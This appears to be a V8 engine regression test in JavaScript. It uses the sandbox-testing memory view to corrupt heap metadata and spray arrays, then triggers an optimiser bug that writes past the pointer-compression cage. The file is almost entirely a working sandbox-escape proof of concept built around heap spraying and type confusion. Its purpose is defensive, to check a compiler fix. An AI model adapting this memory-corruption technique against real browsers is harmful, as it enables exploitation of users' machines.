// Copyright 2026 the V8 project authors. All rights reserved.
// Use of this source code is governed by a BSD-style license that can be
// found in the LICENSE file.

// Flags: --sandbox-testing --allow-natives-syntax

// Forwarding an uncaged StoreOp(TaggedSigned) into LoadOp(AnyTagged) for
// Context::PREVIOUS_INDEX (`LoadContextSlotNoCells` in Turbolev) must also
// decompress the replacement into the main pointer-compression cage so an
// outer context slot offset > 1 MiB cannot cross the 4 GiB + 1 MiB zero
// segment.

const mv = new Sandbox.MemoryView(0, 0x100000000);
const u8 = new Uint8Array(mv);
const u16 = new Uint16Array(mv);
const u32 = new Uint32Array(mv);

const kMapType = Sandbox.getInstanceTypeIdFor('MAP_TYPE');
const kJSObjectType = Sandbox.getInstanceTypeIdFor('JS_OBJECT_TYPE');
const kFuncNoProtoType =
    Sandbox.getInstanceTypeIdFor('JS_FUNCTION_WITHOUT_PROTOTYPE_TYPE');
const kDescArrayType = Sandbox.getInstanceTypeIdFor('DESCRIPTOR_ARRAY_TYPE');
const kScopeInfoType = Sandbox.getInstanceTypeIdFor('SCOPE_INFO_TYPE');
const kFuncContextType = Sandbox.getInstanceTypeIdFor('FUNCTION_CONTEXT_TYPE');
const kNameToIndexTableType =
    Sandbox.getInstanceTypeIdFor('NAME_TO_INDEX_HASH_TABLE_TYPE');
const kJSArrayType = Sandbox.getInstanceTypeIdFor('JS_ARRAY_TYPE');

const kInstanceTypeOffset = Sandbox.getFieldOffset(kMapType, 'instance_type');
const kInObjectStartOffset = Sandbox.getFieldOffset(
    kMapType, 'inobject_properties_start_or_constructor_function_index');
const kUnusedOffset =
    Sandbox.getFieldOffset(kMapType, 'used_or_unused_instance_size_in_words');
const kDescriptorsOffset =
    Sandbox.getFieldOffset(kMapType, 'instance_descriptors');
const kBackPointerOffset = Sandbox.getFieldOffset(
    kMapType, 'constructor_or_back_pointer_or_native_context');
const kEntriesOffset = Sandbox.getFieldOffset(kDescArrayType, 'entries');
const kContextOffset = Sandbox.getFieldOffset(kFuncNoProtoType, 'context');
const kSiLocalCountOff =
    Sandbox.getFieldOffset(kScopeInfoType, 'context_local_count');
const kSiDataOff = Sandbox.getFieldOffset(kScopeInfoType, 'data');
const kCtxLengthOff = Sandbox.getFieldOffset(kFuncContextType, 'length');
const kCtxScopeInfoOff = Sandbox.getFieldOffset(kFuncContextType, 'scope_info');
const kCtxElementsOff = Sandbox.getFieldOffset(kFuncContextType, 'elements');
const kHtLengthOff = Sandbox.getFieldOffset(kNameToIndexTableType, 'length');
const kHtObjectsOff = Sandbox.getFieldOffset(kNameToIndexTableType, 'objects');
const kElementsOffset = Sandbox.getFieldOffset(kJSArrayType, 'elements');

function findDetailsAddr(mapAddr, keyTagged) {
  const desc = u32[(mapAddr + kDescriptorsOffset) >>> 2] - 1;
  for (let off = kEntriesOffset; off < kEntriesOffset + 32 * 4; off += 12) {
    if (u32[(desc + off) >>> 2] === keyTagged) return desc + off + 4;
  }
  throw new Error('descriptor not found');
}

// > 175 context locals force a ScopeInfo name->index table at `kSiDataOff`.
const scopeObj = new Function(
    Array.from({length: 200}, (_, i) => `var v${i} = ${i};`).join('') +
    'let keep = () => ' +
    Array.from({length: 200}, (_, i) => `v${i}`).join('+') + ';' +
    'function makeMid() {' +
    '  let localM = 7;' +
    '  function makeWriter() {' +
    '    return (val) => { "use strict"; v199 = val; return localM; };' +
    '  }' +
    '  return makeWriter;' +
    '}' +
    'return {makeMid, keep};')();

const ctx0 =
    u32[(Sandbox.getAddressOf(scopeObj.keep) + kContextOffset) >>> 2] - 1;
const si0 = u32[(ctx0 + kCtxScopeInfoOff) >>> 2] - 1;
const ht0 = u32[(si0 + kSiDataOff) >>> 2] - 1;
const infoOff = kSiDataOff + 4;
const key0 = (Sandbox.getAddressOf('v199') | 1) >>> 0;
let origIdx = -1;
for (let i = 0; i < u32[(ht0 + kHtLengthOff) >>> 2]; i++) {
  if (u32[(ht0 + kHtObjectsOff + i * 4) >>> 2] === key0) {
    origIdx = u32[(ht0 + kHtObjectsOff + (i + 1) * 4) >>> 2] >>> 1;
    break;
  }
}
const goodInfo = u32[(si0 + infoOff + origIdx * 4) >>> 2];
const fillDouble =
    new Float64Array(new Uint32Array([goodInfo, goodInfo]).buffer)[0];

const kTargetAddr = 0x100200000;
const kDesiredOff = 0x300000;
const kChunkElems = 0x100000;  // 8 MiB FixedDoubleArray
const kChunkBytes = kChunkElems * 8;
const spray = [];
const chunks = [];
function inChunks(addr) {
  return chunks.some(([lo, hi]) => addr >= lo && addr + 0x1000 < hi);
}
let bigIdx = -1;
for (let k = 0; k < 4 && bigIdx === -1; k++) {
  const arr = new Array(kChunkElems);
  arr.fill(fillDouble);
  spray.push(arr);
  const elems = u32[(Sandbox.getAddressOf(arr) + kElementsOffset) >>> 2] - 1;
  chunks.push([elems + 0x1000, elems + kChunkBytes - 0x1000]);
  const cCtx =
      u32[(Sandbox.getAddressOf(scopeObj.keep) + kContextOffset) >>> 2] - 1;
  const cSi = u32[(cCtx + kCtxScopeInfoOff) >>> 2] - 1;
  for (let i = chunks.length - 1; i >= 0 && bigIdx === -1; i--) {
    for (let st = chunks[i][0] + 0x10000; st < chunks[i][1] - 0x10000;
         st += 0x100000) {
      const idx = (st - (cSi + infoOff)) >>> 2;
      const slotOff = kCtxElementsOff + (idx + 2) * 4;
      if (slotOff >= kDesiredOff && slotOff < 0x7e000000 &&
          inChunks(cCtx + slotOff)) {
        bigIdx = idx;
        break;
      }
    }
  }
}

const curCtx =
    u32[(Sandbox.getAddressOf(scopeObj.keep) + kContextOffset) >>> 2] - 1;
const curSi = u32[(curCtx + kCtxScopeInfoOff) >>> 2] - 1;
const curHt = u32[(curSi + kSiDataOff) >>> 2] - 1;
const vKey = (Sandbox.getAddressOf('v199') | 1) >>> 0;
let idxAddr = 0;
for (let i = 0; i < u32[(curHt + kHtLengthOff) >>> 2]; i++) {
  if (u32[(curHt + kHtObjectsOff + i * 4) >>> 2] === vKey) {
    idxAddr = curHt + kHtObjectsOff + (i + 1) * 4;
    break;
  }
}
const savedSiCnt = u32[(curSi + kSiLocalCountOff) >>> 2];
const origSiCnt = savedSiCnt >>> 1;
const newSiCnt = bigIdx + 4;
u32[(curSi + infoOff + bigIdx * 4) >>> 2] = goodInfo;
for (let t = 0; t < 16; t++) {
  u32[(curSi + infoOff + (newSiCnt + t) * 4) >>> 2] =
      u32[(curSi + infoOff + (origSiCnt + t) * 4) >>> 2];
}

const fn1 = scopeObj.makeMid()();
const fn2 = scopeObj.makeMid()();

u32[(curSi + kSiLocalCountOff) >>> 2] = (newSiCnt << 1) >>> 0;
u32[idxAddr >>> 2] = (bigIdx << 1) >>> 0;
u32[(curCtx + kCtxLengthOff) >>> 2] = ((bigIdx + 16) << 1) >>> 0;
fn1(0x1337133);
fn2(0x1337133);

let slotOff = -1;
for (let h = 0; h <= 8; h++) {
  const off = kCtxElementsOff + (bigIdx + h) * 4;
  if (u32[(curCtx + off) >>> 2] === (0x1337133 << 1)) {
    slotOff = off;
    break;
  }
}
const smiArg = (((kTargetAddr - slotOff + 1) | 0) >> 1) - 1;

// First in-object property `x` of a plain JSObject is at offset +12, matching
// Context::kPreviousOffset (+12, Context::PREVIOUS_INDEX).
function makeDonorObj() {
  const o = {x: 1, y: 2};
  o.x = 3;
  return o;
}
const d1 = makeDonorObj();
const d2 = makeDonorObj();
const donorObjMap = u32[Sandbox.getAddressOf(d1) >>> 2];

fn1.c = d1;
fn1.c = d2;
fn2.c = d1;
fn2.c = d2;

function trigger(f, smi, val, doStore, doCall) {
  const c = f.c;
  const s = (smi + 1) | 0;
  const v = (val + 1) | 0;
  if (doStore) {
    c.x = s;
    if (doCall) {
      return f(v);
    }
  }
  return 0;
}

%PrepareFunctionForOptimization(fn1);
%PrepareFunctionForOptimization(fn2);
%PrepareFunctionForOptimization(trigger);
for (let i = 0; i < 30; i++) {
  trigger((i & 1) ? fn1 : fn2, i, i, true, true);
}

const fnDonor = {a: 1, b: 2, c: d1};
fnDonor.c = d2;
const cKey = (Sandbox.getAddressOf('c') | 1) >>> 0;
const cDonorDetails =
    u32[findDetailsAddr(u32[Sandbox.getAddressOf(fnDonor) >>> 2] - 1, cKey) >>>
        2];

const mapC = u32[Sandbox.getAddressOf(fn1) >>> 2] - 1;
const map0 = u32[(mapC + kBackPointerOffset) >>> 2] - 1;
const detAddr = findDetailsAddr(mapC, cKey);
const saved = [
  u16[(map0 + kInstanceTypeOffset) >>> 1],
  u8[map0 + kInObjectStartOffset],
  u8[map0 + kUnusedOffset],
  u16[(mapC + kInstanceTypeOffset) >>> 1],
  u8[mapC + kInObjectStartOffset],
  u32[detAddr >>> 2],
];
const startWords = kContextOffset / 4;
u16[(map0 + kInstanceTypeOffset) >>> 1] = kJSObjectType;
u8[map0 + kInObjectStartOffset] = startWords;
u8[map0 + kUnusedOffset] = 1;
u16[(mapC + kInstanceTypeOffset) >>> 1] = kJSObjectType;
u8[mapC + kInObjectStartOffset] = startWords;
u32[detAddr >>> 2] = cDonorDetails;

%OptimizeFunctionOnNextCall(trigger);
trigger(fn1, 0, 0, false, false);

u32[detAddr >>> 2] = saved[5];
u8[mapC + kInObjectStartOffset] = saved[4];
u16[(mapC + kInstanceTypeOffset) >>> 1] = saved[3];
u8[map0 + kUnusedOffset] = saved[2];
u8[map0 + kInObjectStartOffset] = saved[1];
u16[(map0 + kInstanceTypeOffset) >>> 1] = saved[0];

const midCtx1 = u32[(Sandbox.getAddressOf(fn1) + kContextOffset) >>> 2] - 1;
u32[midCtx1 >>> 2] = donorObjMap;

trigger(fn1, smiArg, 0x21212120, true, true);
